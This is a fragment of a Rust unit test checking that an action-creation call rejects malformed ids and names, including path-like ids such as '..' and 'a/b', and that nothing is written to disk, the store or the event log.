    }

    #[test]
    fn invalid_id_or_name_is_invalid_params_and_writes_nothing() {
        let mut env = Env::new();
        for id in ["", "A", "-a", "a/b", "..", "a b", &"a".repeat(65)] {
            assert_eq!(
                code(create(&mut env, id, "x", None)),
                ErrorCode::InvalidParams,
                "{id:?}"
            );
        }
        assert_eq!(
            code(create(&mut env, "ok", "   ", None)),
            ErrorCode::InvalidParams
        );
        assert_eq!(
            code(create(&mut env, "ok", &"あ".repeat(101), None)),
            ErrorCode::InvalidParams
        );
        assert!(!env.action_dir("ok").exists());
        assert!(env.store().action_ids().is_empty());
        assert!(env.events().is_empty());
        // params の形が違う
        assert!(Request::from_parts("action.create", json!({"id": "a"})).is_err());
    }
}
